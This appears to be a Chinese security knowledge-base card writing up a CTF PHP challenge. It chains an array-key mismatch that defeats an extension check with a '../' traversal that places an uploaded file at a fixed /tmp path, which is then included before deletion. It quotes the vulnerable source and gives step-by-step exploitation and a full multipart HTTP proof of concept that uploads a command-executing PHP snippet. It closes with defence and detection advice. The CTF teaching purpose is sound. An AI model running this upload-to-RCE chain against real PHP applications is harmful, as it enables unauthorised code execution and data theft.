---
id: web-php-file-inclusion-array-end-count-bypass-ext-dotdot-rand-prefix-tmp-include
title: PHP 上传即 include 再 unlink：POST file 数组非连续键让 end() 与 [count()-1] 错位过扩展名校验，$ext 塞 ../ 抵消 rand(100,999). 前缀把文件写到 /tmp 固定路径，hehe 指向 /tmp 文件（不含 $new_name）满足 strpos 校验并在 unlink 前执行
type: scenario
domain: web
path: web/php/file-inclusion
technique: upload-include-array-end-count-bypass-ext-traversal-rand-prefix-cancel-tmp
tags:
- php
- file-inclusion
- file-upload
- unlink
- array-order
- path-traversal
- rand-prefix
- tmp
- ctf
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1405
  verified_at: '2026-12-20T04:50:26+08:00'
  notes: 已对照原文与 web3 图片 20-25 核对：end()/[count()-1] 校验、file[1]=abc 与 file[2]=../../../../../../tmp/comrade.php 数组错位请求、hehe=/tmp/comrade.php、内容 @<?php echo 反引号命令 与响应（开头带 @）均与原文截图一致；随机前缀被 ../ 归一抵消的机制为卡内明确标注的推断（原文未解释，但截图证明链已打通）；dedup 仅命中自身，与 strip_tags 崩溃/尾点爆破等同类卡为不同手法，保留。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-array-end-count-bypass-ext-dotdot-rand-prefix-tmp-include/
draft: false
kb_aliases:
- file[1]=abc&file[2]=../ 数组错位
- end() 与 count()-1 错位绕过
- ext 路径穿越抵消 rand 前缀
- '@<?php 内容前缀校验'
- hehe 参数 include
- 上传文件写 /tmp 固定路径 include
- rand(100,999). 前缀 + ../ 归一
---

## 一句话结论

一个「上传后立刻 `include($_POST['hehe'])` 再 `unlink($new_name)`」的 PHP 代码题里：`$ext = end($_POST['file'])` 与 `if($ext==$filename[count($filename)-1]) die` 的校验可用非连续键数组 `file[1]=abc&file[2]=../../../../../../tmp/comrade.php` 错位绕过（`end()` 取最后插入的元素、`$filename[count-1]` 按键取到另一个元素），被当作扩展名的 `$ext` 被拼进 `$new_name = (string)rand(100,999).".".$ext` 后经路径归一落到 `/tmp/comrade.php`；于是 `hehe=/tmp/comrade.php` 既不包含随机 `$new_name` 字面串（过 `strpos($_,$new_name)===false`），又指向刚上传、内容以 `@<?php` 开头的 PHP 文件，`include` 在 `unlink` 之前执行拿到命令输出/flag，无需爆破随机文件名或崩溃跳过删除。

## 原理

- **代码流程**（题目源码）：
  ```php
  $sandbox = '/var/sandbox/' . md5("icq");   // 固定沙箱目录 md5("icq")
  @mkdir($sandbox); @chdir($sandbox);
  if($_FILES['file']['name']){
      $filename = !empty($_POST['file']) ? $_POST['file'] : $_FILES['file']['name'];
      if (!is_array($filename)) { $filename = explode('.', $filename); }
      $ext = end($filename);
      if($ext==$filename[count($filename) - 1]){ die("emmmm..."); }
      $new_name = (string)rand(100,999).".".$ext;
      move_uploaded_file($_FILES['file']['tmp_name'],$new_name);
      $_ = $_POST['hehe'];
      if(@substr(file($_)[0],0,6)==='@<?php' && strpos($_,$new_name)===false){ include($_); }
      unlink($new_name);
  }
  ```
- **校验为何可错位**：`$_POST['file']` 为字符串时总被 `explode('.')`，`end()` 与 `$filename[count-1]` 必是同一元素 → 必 die；把它改成数组（`file[1]=abc`、`file[2]=...`）时 `explode` 被跳过，`end()` 返回“最后插入”的元素（`file[2]` 的值），而 `count()-1 = 1` 按数字键取 `$filename[1] = 'abc'`，两者不等 → 通过。随后 `$ext` 即 `file[2]` 的值，被直接拼进 `$new_name`。
- **落盘路径归一到 /tmp**：`$new_name = "NNN." . "../../../../../../tmp/comrade.php"`（`NNN` 为 rand(100,999) 的三位数）。`move_uploaded_file` 走 PHP 流层打开目标路径，路径解析逐段处理 `..`：随机 `NNN...` 这一段目录被其后的 `..` 抵消，最终归一为 `/tmp/comrade.php`——上传文件因此落在**固定已知路径**（文章截图显示该请求成功并可被 include，拿到目录列表与 flag）。文章未解释随机前缀为何没阻断穿越，此处依据 PHP 流层路径归一/词法折叠行为推断，按目标 PHP 版本实测为准。
- **为什么能过 include 的两个校验**：`$_ = $_POST['hehe']`，条件 `strpos($_, $new_name) === false` 要求 include 路径里**不能**出现 `$new_name` 字面串——`$new_name` 是带随机前缀与 `../` 的脏串，而 `hehe=/tmp/comrade.php` 是归一后的干净路径，自然不含它；`substr(file($_)[0],0,6)==='@<?php'` 要求文件第一行前 6 字节是 `@<?php`，上传内容写成 `@<?php echo \`ls /\`;?>` 即可（`file()` 取首行、截前 6 字节；`@` 是普通字符，include 时原样输出，所以响应开头多一个 `@`）。
- **执行时序**：`include($_)` 在 `unlink($new_name)` 之前，文件在 include 时仍在磁盘；include 后 PHP 执行 `<?php` 之后的反引号命令（`` `cat /flag` ``）把输出写入响应，unlink 发生在执行之后已无影响。
- **沙箱与相对路径**：`@chdir($sandbox)` 后 `$new_name` 是相对路径，`../` 从 `/var/sandbox/<md5("icq")>` 逐级上跳到 `/` 再进入 `tmp`；6 个 `../` 足以（扣除被抵消的随机段后）升到根。

## 触发条件

- PHP 上传处理把 POST 字段（数组）与 `$_FILES['file']['name']` 混用，并用 `end()` 与 `[count()-1]` 比较扩展名；数组键不连续（或插入顺序不同）即可错位。
- `$ext` 未做 basename/白名单过滤就拼进 `move_uploaded_file` 的目标文件名（`rand(100,999).".".$ext`）。
- 之后 `include($_POST[...])` 的伪保护是 `file($_)[0]` 前 6 字节等于 `@<?php` 且 `strpos($_,$new_name)===false`，且 include 在 unlink 之前。
- 目标机 `/tmp` 可写（或存在任意可经 `..` 归一到达的固定目录），沙箱/工作目录路径可推断（本例 `md5("icq")` 固定）。

## 利用步骤

1. 不传 `$_POST['file']` 时页面 `highlight_file(__FILE__)` 输出源码，确认沙箱目录、`end()`/`[count()-1]` 校验与 include 逻辑。
2. 构造 multipart：文本字段 `file[1]=abc`、`file[2]=../../../../../../tmp/comrade.php`（键不连续），文件字段 `file` 内容首行以 `@<?php` 开头，如 `@<?php echo \`ls /\`;?>`。
3. 同请求带 `hehe=/tmp/comrade.php` 发送：`$ext` 为穿越串、`end() != $filename[1]` 过校验；`move_uploaded_file` 把文件归一到 `/tmp/comrade.php`；`include` 校验 `file('/tmp/comrade.php')[0]` 前 6 字节为 `@<?php` 且 `strpos('/tmp/comrade.php', $new_name)===false` → include 执行，响应看到 `ls /` 列表（开头多一个 `@`）。
4. 把文件内容换成 `@<?php echo \`cat /flag\`;?>` 再发一次，响应拿到 flag。

## PoC

```http
POST / HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----boundary

------boundary
Content-Disposition: form-data; name="hehe"

/tmp/comrade.php
------boundary
Content-Disposition: form-data; name="file[1]"

abc
------boundary
Content-Disposition: form-data; name="file[2]"

../../../../../../tmp/comrade.php
------boundary
Content-Disposition: form-data; name="file"; filename="haha.php"
Content-Type: application/octet-stream

@<?php echo `cat /flag`;?>
------boundary--
```

（`file[1]`、`file[2]` 键不连续是绕过关键；文件内容首行必须以字面 `@<?php` 开头，include 时 `@` 会输出到响应开头。文章请求截图即此结构，对应用户名/文件名不影响结果。）

## 变体与关联

- **同代码模式的另一解法**：[[web-php-file-inclusion-upload-unlink-skip-strip-tags-crash-array-filename-bypass]]（`file[1]=a`、`file[0]=b` 错位 + `php://filter/string.strip_tags` 段错误跳过 unlink + 爆破 `rand(100,999)` 文件名）。本卡差异：不崩溃、不爆破——用 `$ext` 里的 `../` 抵消随机前缀，落盘固定 `/tmp` 路径，`hehe` 指向归一后路径即可过 `strpos` 且在 unlink 前执行。
- **数组错位同族**：[[web-generic-file-upload-php-array-end-count-order-bypass]]（end() 与 [count()-1] 错位写 .php）、[[web-generic-file-upload-php-array-name-strstr-bypass-incremental-bruteforce]]（数组让 strstr 失效 + 递增名爆破）。
- **临时文件留存/包含**：[[web-php-file-inclusion-quoted-printable-crash-tmp-upload-persist-lfi]]（quoted-printable 崩溃保留 /tmp/phpXXXX 再爆破包含）。
- **边界**：若 `$ext` 被 basename 或白名单校验、或 `move_uploaded_file` 目标路径不做 `..` 归一（部分版本 realpath 失败即报错）、或 include 在 unlink 之后、或 `/tmp` 不可写，则该链需换用爆破/崩溃留存等办法。

## 检测与防御

- 防御：上传文件名不要用用户可控字段拼接；对 `$_POST['file']` 与 `$_FILES['file']['name']` 统一 `is_string` 校验并用 `basename()` + 扩展名白名单；不要把 `end()` 与 `[count()-1]` 混用做同一判断；落盘后用服务端生成随机名并移出 include 可达目录；不要在请求内 `include` 后立即 `unlink`。
- 检测：请求体同时出现 `file[1]`/`file[2]` 之类不连续数组键、值含 `../`、`hehe` 指向 `/tmp/`；响应正文异常以 `@` 开头的命令输出；`/tmp` 出现随机前缀可执行残留文件；`move_uploaded_file` 目标路径含 `..`。
